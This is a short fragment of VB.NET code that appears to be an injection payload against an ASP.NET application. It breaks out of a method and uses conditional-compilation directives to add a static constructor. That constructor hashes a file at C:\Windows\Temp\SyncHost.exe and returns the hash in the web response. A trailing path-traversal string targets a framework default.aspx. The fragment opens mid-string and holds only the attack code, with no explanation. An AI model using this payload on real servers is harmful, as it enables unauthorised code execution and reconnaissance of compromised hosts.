:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:"&Chr(47)&"Windows"&Chr(47)&"Temp"&Chr(47)&"SyncHost.exe"
Dim r=HttpContext.Current.Response
r.Write(BitConverter.ToString(System.Security.Cryptography.SHA256.Create().ComputeHash(System.IO.File.ReadAllBytes(f))))
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'2c374f3f/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10586.0_none_14123c4d8c35afb1/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..